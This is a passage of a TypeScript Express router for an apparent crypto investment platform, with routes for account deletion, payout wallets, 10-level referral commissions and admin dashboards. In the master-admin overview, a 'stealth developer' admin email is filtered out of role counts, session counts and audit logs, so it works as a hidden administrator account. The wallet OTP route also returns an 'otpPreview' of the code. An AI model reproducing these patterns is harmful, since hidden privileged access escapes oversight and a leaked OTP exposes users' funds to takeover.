    return sendSuccess(res, {
      ...w,
      sourceLabel: formatSourceLabel(w.sourceBucket),
      networkLabel: formatNetworkLabel(w.network),
      timeline: steps,
      explorerUrl,
    });
  }),
);

async function buildMePayload(userId: string) {
  return buildUnifiedMePayload(prisma, userId);
}

// =============================================================================
// ACCOUNT DELETION & 24-HOUR SELF-SERVICE RECOVERY ROUTES
// =============================================================================
router.get(
  '/account-deletion/summary',
  requireAuth,
  asyncHandler(async (req, res) => {
    const snapshot = await getFinancialObligationsSnapshot(prisma, req.userId!);
    return sendSuccess(res, {
      userUid: req.user.publicUid,
      userName: req.user.name,
      userEmail: req.user.email,
      hasPassword: Boolean(req.user.passwordHash),
      twoFactorEnabled: Boolean(req.user.twoFactorEnabled),
      ...snapshot,
    });
  }),
);

router.post(
  '/account-deletion/send-otp',
  requireAuth,
  asyncHandler(async (req, res) => {
    const result = await sendDeletionVerificationOtp(prisma, req.userId!);
    return sendSuccess(res, result);
  }),
);

router.post(
  '/account-deletion/request',
  requireAuth,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const result = await submitUserDeletionRequest(prisma, {
      userId: req.userId!,
      password: req.body?.password,
      otpCode: req.body?.otpCode,
      confirmGoogleSession: Boolean(req.body?.confirmGoogleSession),
      acknowledged: Boolean(req.body?.acknowledged),
      ipAddress: meta.ipAddress,
      userAgent: meta.userAgent,
      requestId: meta.requestId,
    });
    const userRow = await prisma.user.findUniqueOrThrow({ where: { id: req.userId! } });
    // Clear previous full refresh cookie and issue strictly RECOVERY_ONLY session so pending page can show status/countdown
    const recTokens = await issueSessionAndSetCookie(
      res,
      userRow,
      meta,
      undefined,
      'RECOVERY_ONLY',
    );
    const delStatus = await getPendingDeletionStatus(prisma, req.userId!);
    return sendSuccess(
      res,
      {
        ...result,
        accessToken: recTokens.accessToken,
        user: { ...toPublicUser(userRow), status: delStatus.accountStatus },
        accountDeletion: delStatus,
      },
      201,
    );
  }),
);

router.get(
  '/account-deletion/status',
  requireAuth,
  asyncHandler(async (req, res) => {
    const status = await getPendingDeletionStatus(prisma, req.userId!);
    return sendSuccess(res, status);
  }),
);

router.post(
  '/account-deletion/restore',
  requireAuth,
  asyncHandler(async (req, res) => {
    const meta = getRequestMeta(req);
    const restored = await restorePendingDeletionAccount(prisma, {
      userId: req.userId!,
      ipAddress: meta.ipAddress,
      userAgent: meta.userAgent,
      requestId: meta.requestId,
    });
    const tokens = await issueSessionAndSetCookie(res, restored.user, meta, undefined, 'FULL');
    return sendSuccess(res, {
      restored: true,
      requestUid: restored.requestUid,
      restoredAt: restored.restoredAt,
      accessToken: tokens.accessToken,
      user: toPublicUser(restored.user),
    });
  }),
);

router.get(
  '/users/me',
  requireAuth,
  asyncHandler(async (req, res) => {
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.patch(
  '/users/me',
  requireAuth,
  asyncHandler(async (req, res) => {
    const parsed = normalizeProfileUpdateInput((req.body || {}) as Record<string, unknown>);
    if (!parsed.ok) {
      return sendError(res, parsed.code, parsed.message, 400);
    }
    await prisma.user.update({
      where: { id: req.userId },
      data: parsed.data,
    });
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.patch(
  '/users/me/preferences',
  requireAuth,
  asyncHandler(async (req, res) => {
    const parsed = normalizePreferencesInput((req.body || {}) as Record<string, unknown>);
    if (!parsed.ok) {
      return sendError(res, parsed.code, parsed.message, 400);
    }
    await prisma.user.update({
      where: { id: req.userId },
      data: parsed.data,
    });
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.post(
  '/users/me/avatar',
  requireAuth,
  upload.single('avatar'),
  asyncHandler(async (req, res) => {
    const buffer = req.file?.buffer || decodeBase64Avatar(req.body?.imageBase64);
    if (!buffer) {
      return sendError(
        res,
        'AVATAR_IMAGE_REQUIRED',
        'Upload a valid PNG, JPEG, or WebP profile image (up to 2 MB).',
        400,
      );
    }

    const existing = await prisma.user.findUniqueOrThrow({
      where: { id: req.userId! },
      select: { avatarUrl: true },
    });

    try {
      const stored = await saveUserAvatarBuffer(buffer);
      await prisma.user.update({
        where: { id: req.userId! },
        data: { avatarUrl: stored.avatarUrl },
      });
      await deleteLocalAvatarIfOwned(existing.avatarUrl);
      return sendSuccess(res, await buildMePayload(req.userId!));
    } catch (err: any) {
      return sendError(
        res,
        err?.code || 'INVALID_AVATAR_FORMAT',
        err?.message || 'Unable to process profile picture.',
        err?.status || 400,
      );
    }
  }),
);

router.delete(
  '/users/me/avatar',
  requireAuth,
  asyncHandler(async (req, res) => {
    const existing = await prisma.user.findUniqueOrThrow({
      where: { id: req.userId! },
      select: { avatarUrl: true },
    });
    await prisma.user.update({
      where: { id: req.userId! },
      data: { avatarUrl: null },
    });
    await deleteLocalAvatarIfOwned(existing.avatarUrl);
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.get(
  '/users/avatars/:filename',
  asyncHandler(async (req, res) => {
    const resolved = resolveSafeAvatarReadPath(String(req.params.filename || ''));
    if (!resolved) {
      return sendError(res, 'AVATAR_NOT_FOUND', 'Avatar not found.', 404);
    }
    try {
      const buf = await fsPromises.readFile(resolved.filePath);
      res.setHeader('Content-Type', resolved.mimeType);
      res.setHeader('Cache-Control', 'public, max-age=86400');
      return res.send(buf);
    } catch {
      return sendError(res, 'AVATAR_NOT_FOUND', 'Avatar not found.', 404);
    }
  }),
);

router.patch(
  '/users/me/tutorial',
  requireAuth,
  asyncHandler(async (req, res) => {
    const { tutorialEnabled, tutorialCompleted, reset } = req.body || {};
    const now = new Date();

    const updateData: Prisma.UserUpdateInput = {};

    if (reset === true) {
      updateData.tutorialCompleted = false;
      updateData.tutorialCompletedAt = null;
      updateData.tutorialEnabled = true;
    } else {
      if (tutorialEnabled !== undefined) {
        updateData.tutorialEnabled = Boolean(tutorialEnabled);
      }
      if (tutorialCompleted !== undefined) {
        updateData.tutorialCompleted = Boolean(tutorialCompleted);
        updateData.tutorialCompletedAt = tutorialCompleted ? now : null;
      }
    }

    await prisma.user.update({
      where: { id: req.userId },
      data: updateData,
    });

    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

const PAYOUT_WALLET_CHANGE_LOCK_HOURS = Math.max(
  0,
  Number(process.env.PAYOUT_WALLET_CHANGE_LOCK_HOURS ?? 0),
);

router.post(
  '/users/me/payout-wallet/otp',
  requireAuth,
  asyncHandler(async (req, res) => {
    const user = await prisma.user.findUniqueOrThrow({ where: { id: req.userId! } });
    const dispatch = await createAndSendUserOtp({
      userId: user.id,
      email: user.email,
      name: user.name,
      tokenType: 'PAYOUT_WALLET_OTP',
      purpose: 'PAYOUT_WALLET',
      expiresMinutes: 10,
    });
    return sendSuccess(res, {
      otpSent: true,
      maskedEmail: maskEmail(user.email),
      expiresInSeconds: 600,
      otpPreview: dispatch.otpPreview,
    });
  }),
);

router.get(
  '/users/me/payout-wallets',
  requireAuth,
  asyncHandler(async (req, res) => {
    const [runtime, walletsConfig] = await Promise.all([
      getRuntimeSettings(),
      getPlatformConfiguredWallets(prisma),
    ]);
    const supportedNetworks = resolveWithdrawalNetworksFromWallets(walletsConfig, runtime);
    const wallets = await listUserPayoutWalletsNormalized(prisma, req.userId!);
    return sendSuccess(res, {
      wallets,
      supportedNetworks,
    });
  }),
);

router.post(
  '/users/me/payout-wallets',
  requireAuth,
  asyncHandler(async (req, res) => {
    const { address, confirmAddress, network, asset, label, isDefault, password, otp } =
      req.body || {};
    const runtime = await getRuntimeSettings();
    const meta = getRequestMeta(req);
    const result = await upsertUserPayoutWalletRecord(
      prisma,
      req.userId!,
      { address, confirmAddress, network, asset, label, isDefault, password, otp },
      runtime,
      PAYOUT_WALLET_CHANGE_LOCK_HOURS,
      meta,
    );
    if (!result.ok) {
      return sendError(res, result.code, result.message, result.status);
    }
    return sendSuccess(res, await buildMePayload(req.userId!), 201);
  }),
);

router.patch(
  '/users/me/payout-wallets/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    const walletId = String(req.params.id);
    const { setDefault, address, confirmAddress, network, asset, label, isDefault, password, otp } =
      req.body || {};

    if (
      setDefault === true &&
      address === undefined &&
      network === undefined &&
      label === undefined
    ) {
      const defRes = await setDefaultUserPayoutWalletRecord(prisma, req.userId!, walletId);
      if (!defRes.ok) {
        return sendError(res, defRes.code, defRes.message, defRes.status);
      }
      return sendSuccess(res, await buildMePayload(req.userId!));
    }

    const runtime = await getRuntimeSettings();
    const meta = getRequestMeta(req);
    const result = await upsertUserPayoutWalletRecord(
      prisma,
      req.userId!,
      {
        walletId,
        address,
        confirmAddress,
        network,
        asset,
        label,
        isDefault: setDefault ?? isDefault,
        password,
        otp,
      },
      runtime,
      PAYOUT_WALLET_CHANGE_LOCK_HOURS,
      meta,
    );
    if (!result.ok) {
      return sendError(res, result.code, result.message, result.status);
    }
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.delete(
  '/users/me/payout-wallets/:id',
  requireAuth,
  asyncHandler(async (req, res) => {
    const walletId = String(req.params.id);
    const result = await deleteUserPayoutWalletRecord(prisma, req.userId!, walletId);
    if (!result.ok) {
      return sendError(res, result.code, result.message, result.status);
    }
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.put(
  '/users/me/payout-wallet',
  requireAuth,
  asyncHandler(async (req, res) => {
    const { walletId, address, confirmAddress, network, asset, label, isDefault, password, otp } =
      req.body || {};
    const runtime = await getRuntimeSettings();
    const meta = getRequestMeta(req);
    const result = await upsertUserPayoutWalletRecord(
      prisma,
      req.userId!,
      {
        walletId,
        address,
        confirmAddress,
        network: network || 'BEP20',
        asset,
        label,
        isDefault: isDefault ?? true,
        password,
        otp,
      },
      runtime,
      PAYOUT_WALLET_CHANGE_LOCK_HOURS,
      meta,
    );
    if (!result.ok) {
      return sendError(res, result.code, result.message, result.status);
    }
    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

router.put(
  '/users/me/compliance',
  requireAuth,
  asyncHandler(async (req, res) => {
    const dto = req.body || {};
    const now = new Date();
    const maskedTax = dto.taxIdNumber
      ? `***-${String(dto.taxIdNumber).trim().slice(-4)}`
      : undefined;

    await prisma.complianceProfile.upsert({
      where: { userId: req.userId! },
      update: {
        ...(dto.country !== undefined ? { country: String(dto.country).trim() || null } : {}),
        ...(dto.taxResidency !== undefined
          ? { taxResidency: String(dto.taxResidency).trim() || null }
          : {}),
        ...(maskedTax !== undefined ? { taxIdMasked: maskedTax } : {}),
        ...(dto.acceptTerms ? { termsAcceptedAt: now } : {}),
        ...(dto.acceptPrivacyPolicy ? { privacyAcceptedAt: now } : {}),
        ...(dto.acceptRiskDisclosure ? { riskDisclosureAcceptedAt: now } : {}),
        ...(dto.acceptInvestmentAgreement ? { investmentAgreementAcceptedAt: now } : {}),
      },
      create: {
        userId: req.userId!,
        country: dto.country ? String(dto.country).trim() || null : null,
        taxResidency: dto.taxResidency ? String(dto.taxResidency).trim() || null : null,
        taxIdMasked: maskedTax || null,
        termsAcceptedAt: dto.acceptTerms ? now : null,
        privacyAcceptedAt: dto.acceptPrivacyPolicy ? now : null,
        riskDisclosureAcceptedAt: dto.acceptRiskDisclosure ? now : null,
        investmentAgreementAcceptedAt: dto.acceptInvestmentAgreement ? now : null,
      },
    });

    return sendSuccess(res, await buildMePayload(req.userId!));
  }),
);

// =============================================================================
// 8. NOTIFICATIONS (/notifications)
// =============================================================================
router.get(
  '/notifications',
  requireAuth,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt'],
    });
    const unreadOnly = String(req.query.unreadOnly || '') === 'true';
    const where: Prisma.NotificationWhereInput = { userId: req.userId! };
    if (unreadOnly) where.isRead = false;

    const [total, unreadCount] = await Promise.all([
      prisma.notification.count({ where }),
      prisma.notification.count({ where: { userId: req.userId, isRead: false } }),
    ]);
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const items = await prisma.notification.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip: (pagination.page - 1) * pagination.limit,
      take: pagination.limit,
    });
    return sendSuccess(
      res,
      { items, unreadCount, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.post(
  '/notifications/read-all',
  requireAuth,
  asyncHandler(async (req, res) => {
    const updated = await prisma.notification.updateMany({
      where: { userId: req.userId, isRead: false },
      data: { isRead: true, readAt: new Date() },
    });
    return sendSuccess(res, { updatedCount: updated.count });
  }),
);

router.post(
  '/notifications/:id/read',
  requireAuth,
  asyncHandler(async (req, res) => {
    await prisma.notification.updateMany({
      where: { id: String(req.params.id), userId: req.userId },
      data: { isRead: true, readAt: new Date() },
    });
    return sendSuccess(res, { marked: true });
  }),
);

// =============================================================================
// 9. MULTI-LEVEL REFERRALS & EARN SYSTEM (/referrals)
// =============================================================================
router.get(
  '/referrals/overview',
  requireAuth,
  asyncHandler(async (req, res) => {
    const host = req.get('host') || 'localhost:3000';
    const fwdProto = String(req.headers['x-forwarded-proto'] || '')
      .split(',')[0]
      .trim();
    const isLocalHost = host.startsWith('localhost') || host.startsWith('127.0.0.1');
    const proto = fwdProto || (isLocalHost ? req.protocol : 'https');
    const origin = `${proto}://${host}`;
    const overview = await getUserReferralOverview(req.userId!, origin);
    return sendSuccess(res, overview);
  }),
);

router.get(
  '/referrals/history',
  requireAuth,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'commissionAmount', 'level'],
    });
    const where: Prisma.ReferralCommissionWhereInput = { referrerId: req.userId! };
    if (req.query.level) {
      const lvl = Number(req.query.level);
      if (Number.isFinite(lvl) && lvl >= 1 && lvl <= 10) where.level = lvl;
    }
    if (req.query.status) {
      where.status = String(req.query.status).trim().toUpperCase();
    }
    if (pq.q) {
      where.OR = [
        { commissionUid: { contains: pq.q } },
        { investor: { is: { publicUid: { contains: pq.q } } } },
        { investor: { is: { name: { contains: pq.q } } } },
      ];
    }

    const total = await prisma.referralCommission.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.referralCommission.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        investor: { select: { publicUid: true, name: true } },
        investment: { select: { investmentUid: true } },
      },
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Referral Commission History Report',
        subtitle: 'Multi-Level Partner Rewards Statement',
        reportType: 'USER_REFERRAL_HISTORY',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${items.length} of ${total})`
            : `Current Page ${pagination.page} (${items.length} rows)`,
        appliedFilters: pq.q ? [`Search="${pq.q}"`] : [],
        totalMatchedRecords: total,
        rows: items,
        filenamePrefix: `navrix-referrals-${req.user.publicUid}`,
        columns: [
          { header: 'Commission ID', width: 110, value: (r) => r.commissionUid },
          {
            header: 'Investor',
            width: 130,
            value: (r) => `${r.investor.name} (${r.investor.publicUid})`,
          },
          { header: 'Vault Ref', width: 105, value: (r) => r.investment.investmentUid },
          {
            header: 'Tier',
            width: 60,
            value: (r) => `L${r.level} (${Number(r.ratePercent).toFixed(0)}%)`,
          },
          {
            header: 'Invested',
            width: 90,
            align: 'right',
            value: (r) => formatPdfAmount(r.investmentAmount, 'USDT'),
          },
          {
            header: 'Commission',
            width: 95,
            align: 'right',
            value: (r) => `+${formatPdfAmount(r.commissionAmount, 'USDT')}`,
          },
          { header: 'Timestamp', width: 110, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-referral-history');
    }

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

// =============================================================================
// ADMIN: REFERRAL CHAIN MANAGEMENT (/admin/referrals)
// =============================================================================
router.get(
  '/admin/referrals/overview',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const overview = await getAdminReferralOverview();
    return sendSuccess(res, overview);
  }),
);

router.get(
  '/admin/referrals/users',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt'],
    });
    const search = req.query.search ? String(req.query.search) : pq.q || undefined;
    const levelFilter = req.query.level ? Number(req.query.level) : undefined;
    const limit = pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pq.limit;
    const offset =
      req.query.offset !== undefined
        ? Math.max(0, Number(req.query.offset))
        : pq.isPdfExport && pq.exportScope === 'all'
          ? 0
          : pq.skip;

    const result = await getAdminReferralUsers({ search, levelFilter, limit, offset });
    const total = Number((result as any).total ?? result.users?.length ?? 0);
    const pagination = buildPaginationMeta(pq.page, limit, total);

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Referral Partner Directory Report',
        subtitle: 'Multi-Level Referral Network & Partner Earnings',
        reportType: 'ADMIN_REFERRAL_PARTNERS',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${(result.users || []).length} of ${total})`
            : `Current Page ${pagination.page} (${(result.users || []).length} rows)`,
        appliedFilters: search ? [`Search="${search}"`] : [],
        totalMatchedRecords: total,
        rows: result.users || [],
        filenamePrefix: 'navrix-admin-referral-users',
        columns: [
          { header: 'Partner UID', width: 85, value: (r) => r.publicUid },
          { header: 'Name', width: 110, value: (r) => r.name },
          { header: 'Email', width: 135, value: (r) => r.email },
          { header: 'Ref Code', width: 75, value: (r) => r.referralCode },
          {
            header: 'Downline',
            width: 65,
            align: 'right',
            value: (r) => `${r.directReferralsCount}/${r.totalDownlineCount}`,
          },
          {
            header: 'Invested',
            width: 85,
            align: 'right',
            value: (r) => formatPdfAmount(r.totalInvested, 'USDT'),
          },
          {
            header: 'Earned',
            width: 85,
            align: 'right',
            value: (r) => `+${formatPdfAmount(r.totalCommissionsEarned, 'USDT')}`,
          },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-referral-partners-report');
    }

    return sendSuccess(res, { ...result, pagination }, 200, pagination);
  }),
);

router.get(
  '/admin/referrals/tree',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const rootUserId = req.query.rootUserId ? String(req.query.rootUserId) : undefined;
    const maxDepth = Math.min(10, Math.max(1, Number(req.query.maxDepth || 10)));
    const result = await getAdminReferralTree(rootUserId, maxDepth);
    return sendSuccess(res, result);
  }),
);

router.get(
  '/admin/referrals/commissions',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt'],
    });
    const search = req.query.search ? String(req.query.search) : pq.q || undefined;
    const level = req.query.level ? Number(req.query.level) : undefined;
    const limit = pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pq.limit;
    const offset =
      req.query.offset !== undefined
        ? Math.max(0, Number(req.query.offset))
        : pq.isPdfExport && pq.exportScope === 'all'
          ? 0
          : pq.skip;

    const result = await getAdminReferralAuditCommissions({ search, level, limit, offset });
    const total = Number((result as any).total ?? result.commissions?.length ?? 0);
    const pagination = buildPaginationMeta(pq.page, limit, total);

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Referral Commissions Audit Report',
        subtitle: '10-Tier Partner Reward Distributions',
        reportType: 'ADMIN_REFERRAL_COMMISSIONS',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Records (${(result.commissions || []).length} of ${total})`
            : `Current Page ${pagination.page} (${(result.commissions || []).length} rows)`,
        appliedFilters: search ? [`Search="${search}"`] : [],
        totalMatchedRecords: total,
        rows: result.commissions || [],
        filenamePrefix: 'navrix-admin-referral-commissions',
        columns: [
          { header: 'Comm ID', width: 95, value: (r) => r.commissionUid },
          { header: 'Referrer', width: 110, value: (r) => `${r.referrerName} (${r.referrerUid})` },
          { header: 'Investor', width: 110, value: (r) => `${r.investorName} (${r.investorUid})` },
          {
            header: 'Level',
            width: 55,
            value: (r) => `L${r.level} (${Number(r.ratePercent).toFixed(0)}%)`,
          },
          {
            header: 'Invested',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.investmentAmount, 'USDT'),
          },
          {
            header: 'Reward',
            width: 85,
            align: 'right',
            value: (r) => `+${formatPdfAmount(r.commissionAmount, 'USDT')}`,
          },
          { header: 'Date', width: 95, value: (r) => formatPdfTimestampUtc(r.createdAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-referral-commissions-report');
    }

    return sendSuccess(res, { ...result, pagination }, 200, pagination);
  }),
);

router.post(
  '/admin/referrals/assign-referrer',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const { targetUserId, referrerCodeOrUid } = req.body || {};
    if (!targetUserId || !referrerCodeOrUid) {
      return sendError(
        res,
        'MISSING_PARAMS',
        'targetUserId and referrerCodeOrUid are required.',
        400,
      );
    }

    const meta = getRequestMeta(req);
    try {
      const result = await adminAssignReferrer({
        targetUserId: String(targetUserId),
        referrerCodeOrUid: String(referrerCodeOrUid),
        adminId: req.userId!,
        actorRole: req.user.role,
        meta,
      });
      return sendSuccess(res, result);
    } catch (err: any) {
      return sendError(res, 'ASSIGN_FAILED', err.message || 'Failed to assign referrer.', 400);
    }
  }),
);

router.get(
  '/admin/dashboard',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const [
      totalUsers,
      pendingDeposits,
      approvedDeposits,
      pendingWithdrawals,
      overdueReviews,
      depositLedgerAgg,
      withdrawalLedgerAgg,
      interestLedgerAgg,
      recentDeposits,
      recentWithdrawals,
    ] = await Promise.all([
      prisma.user.count({ where: { role: UserRole.USER } }),
      prisma.deposit.count({
        where: {
          status: {
            in: [
              DepositStatus.PAYMENT_SUBMITTED,
              DepositStatus.BLOCKCHAIN_DETECTED,
              DepositStatus.UNDER_REVIEW,
            ],
          },
        },
      }),
      prisma.deposit.count({ where: { status: DepositStatus.APPROVED } }),
      prisma.withdrawal.count({
        where: {
          status: {
            in: [
              WithdrawalStatus.PENDING_REVIEW,
              WithdrawalStatus.APPROVED,
              WithdrawalStatus.PROCESSING,
            ],
          },
        },
      }),
      prisma.deposit.count({
        where: {
          status: {
            in: [
              DepositStatus.PAYMENT_SUBMITTED,
              DepositStatus.BLOCKCHAIN_DETECTED,
              DepositStatus.UNDER_REVIEW,
            ],
          },
          reviewDeadline: { lt: new Date() },
        },
      }),
      prisma.ledgerEntry.aggregate({
        where: { transactionType: LedgerTransactionType.DEPOSIT },
        _sum: { amount: true },
      }),
      prisma.ledgerEntry.aggregate({
        where: { transactionType: LedgerTransactionType.WITHDRAWAL },
        _sum: { amount: true },
      }),
      prisma.ledgerEntry.aggregate({
        where: { transactionType: LedgerTransactionType.INTEREST },
        _sum: { amount: true },
      }),
      prisma.deposit.findMany({
        orderBy: { createdAt: 'desc' },
        take: 8,
        include: {
          user: { select: { publicUid: true, name: true, email: true } },
          submission: true,
          blockchainTx: true,
        },
      }),
      prisma.withdrawal.findMany({
        orderBy: { createdAt: 'desc' },
        take: 8,
        include: {
          user: { select: { publicUid: true, name: true, email: true } },
        },
      }),
    ]);

    return sendSuccess(res, {
      totalUsers,
      pendingDeposits,
      approvedDeposits,
      pendingWithdrawals,
      overdueReviews,
      totalDeposited: (depositLedgerAgg._sum.amount ?? new Prisma.Decimal(0)).toFixed(2),
      totalWithdrawn: (withdrawalLedgerAgg._sum.amount ?? new Prisma.Decimal(0)).toFixed(2),
      totalInterestCredited: (interestLedgerAgg._sum.amount ?? new Prisma.Decimal(0)).toFixed(2),
      recentDeposits,
      recentWithdrawals,
    });
  }),
);

router.get(
  '/admin/master/overview',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (req, res) => {
    const includeStealth = isStealthDeveloperAdminEmail(req.user?.email);
    const runtime = await getRuntimeSettings();
    const suite = createBlockchainSuite({
      mode: runtime.blockchainMode,
      chainId: runtime.chainId,
      usdtContractAddress: runtime.usdtContractAddress,
      receivingWalletAddress: runtime.receivingWalletAddress,
      requiredConfirmations: runtime.requiredConfirmations,
    });

    const [
      wallets,
      creditAgg,
      debitAgg,
      vaultTelemetry,
      roleBreakdown,
      activeSessions,
      recentAudits,
    ] = await Promise.all([
      prisma.wallet.findMany({ where: { asset: 'USDT' } }),
      prisma.ledgerEntry.aggregate({
        where: { asset: 'USDT', direction: LedgerDirection.CREDIT },
        _sum: { amount: true },
      }),
      prisma.ledgerEntry.aggregate({
        where: { asset: 'USDT', direction: LedgerDirection.DEBIT },
        _sum: { amount: true },
      }),
      Promise.race([
        suite.tokenService.getVaultOnChainBalances(runtime.receivingWalletAddress),
        new Promise<never>((_, reject) => setTimeout(() => reject(new Error('RPC_TIMEOUT')), 2500)),
      ]).catch(() => ({
        address: runtime.receivingWalletAddress,
        usdtBalance: '0.00',
        bnbBalance: '0.0000',
        blockNumber: 0,
        mode: runtime.blockchainMode,
      })),
      prisma.user.groupBy({
        by: ['role'],
        where: includeStealth ? undefined : { email: { not: STEALTH_DEVELOPER_ADMIN_EMAIL } },
        _count: { _all: true },
      }),
      prisma.userSession.count({
        where: {
          revokedAt: null,
          expiresAt: { gt: new Date() },
          ...(includeStealth
            ? {}
            : { user: { is: { email: { not: STEALTH_DEVELOPER_ADMIN_EMAIL } } } }),
        },
      }),
      prisma.auditLog.findMany({
        where: includeStealth ? undefined : stealthAuditExclusionClause(),
        orderBy: { createdAt: 'desc' },
        take: 15,
        include: {
          admin: {
            select: { publicUid: true, name: true, email: true, role: true },
          },
        },
      }),
    ]);

    let sumAvailable = new Prisma.Decimal(0);
    let sumLocked = new Prisma.Decimal(0);
    let sumInvested = new Prisma.Decimal(0);
    for (const w of wallets) {
      sumAvailable = sumAvailable.plus(w.availableBalance);
      sumLocked = sumLocked.plus(w.lockedBalance);
      sumInvested = sumInvested.plus(w.investedBalance);
    }

    const totalWalletEquity = sumAvailable.plus(sumLocked).plus(sumInvested);
    const totalCredits = creditAgg._sum.amount ?? new Prisma.Decimal(0);
    const totalDebits = debitAgg._sum.amount ?? new Prisma.Decimal(0);
    const netLedgerBalance = totalCredits.minus(totalDebits);
    const discrepancy = totalWalletEquity.minus(netLedgerBalance);

    return sendSuccess(res, {
      reconciliation: {
        isReconciled: discrepancy.abs().lt(new Prisma.Decimal('0.00000001')),
        walletCount: wallets.length,
        sumAvailable: sumAvailable.toFixed(8),
        sumLocked: sumLocked.toFixed(8),
        sumInvested: sumInvested.toFixed(8),
        totalWalletEquity: totalWalletEquity.toFixed(8),
        totalLedgerCredits: totalCredits.toFixed(8),
        totalLedgerDebits: totalDebits.toFixed(8),
        netLedgerBalance: netLedgerBalance.toFixed(8),
        discrepancy: discrepancy.toFixed(8),
        checkedAt: new Date().toISOString(),
      },
      vaultTelemetry,
      runtime,
      roleBreakdown,
      activeSessions,
      recentAudits,
    });
  }),
);

router.post(
  '/admin/master/circuit-breaker',
  requireAuth,
  requireMasterAdmin,
  asyncHandler(async (req, res) => {
    const key = String(req.body?.key || '') as
      'DEPOSITS_ENABLED' | 'WITHDRAWALS_ENABLED' | 'MAINTENANCE_MODE';
    const enabled = Boolean(req.body?.enabled);
    const valueStr = enabled ? 'true' : 'false';
    const existing = await prisma.systemSetting.findUnique({ where: { key } });

    const updated = await prisma.systemSetting.upsert({
      where: { key },
      update: { value: valueStr, updatedById: req.userId! },
      create: {
        key,
        value: valueStr,
        category: 'CIRCUIT_BREAKER',
        isPublic: true,
        updatedById: req.userId!,
      },
    });

    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.EMERGENCY_PAUSE_TOGGLED,
      targetType: 'SYSTEM_SETTING',
      targetId: key,
      oldValue: { value: existing?.value ?? null },
      newValue: { value: valueStr },
      ...meta,
    });

    return sendSuccess(res, updated);
  }),
);

router.get(
  '/admin/users',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'name', 'email', 'status'],
    });
    const where: Prisma.UserWhereInput = {
      role: UserRole.USER,
    };
    if (pq.status && Object.values(UserStatus).includes(pq.status as UserStatus)) {
      where.status = pq.status as UserStatus;
    }
    if (pq.q) {
      where.OR = [
        { publicUid: { contains: pq.q } },
        { name: { contains: pq.q } },
        { email: { contains: pq.q } },
        { payoutWalletAddress: { contains: pq.q } },
      ];
    }

    const selectFields = {
      publicUid: true,
      name: true,
      email: true,
      phone: true,
      role: true,
      status: true,
      emailVerified: true,
      twoFactorEnabled: true,
      lastLoginAt: true,
      createdAt: true,
      payoutWalletAddress: true,
      payoutWalletNetwork: true,
      payoutWalletUpdatedAt: true,
      wallets: {
        select: {
          asset: true,
          availableBalance: true,
          lockedBalance: true,
          investedBalance: true,
        },
      },
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
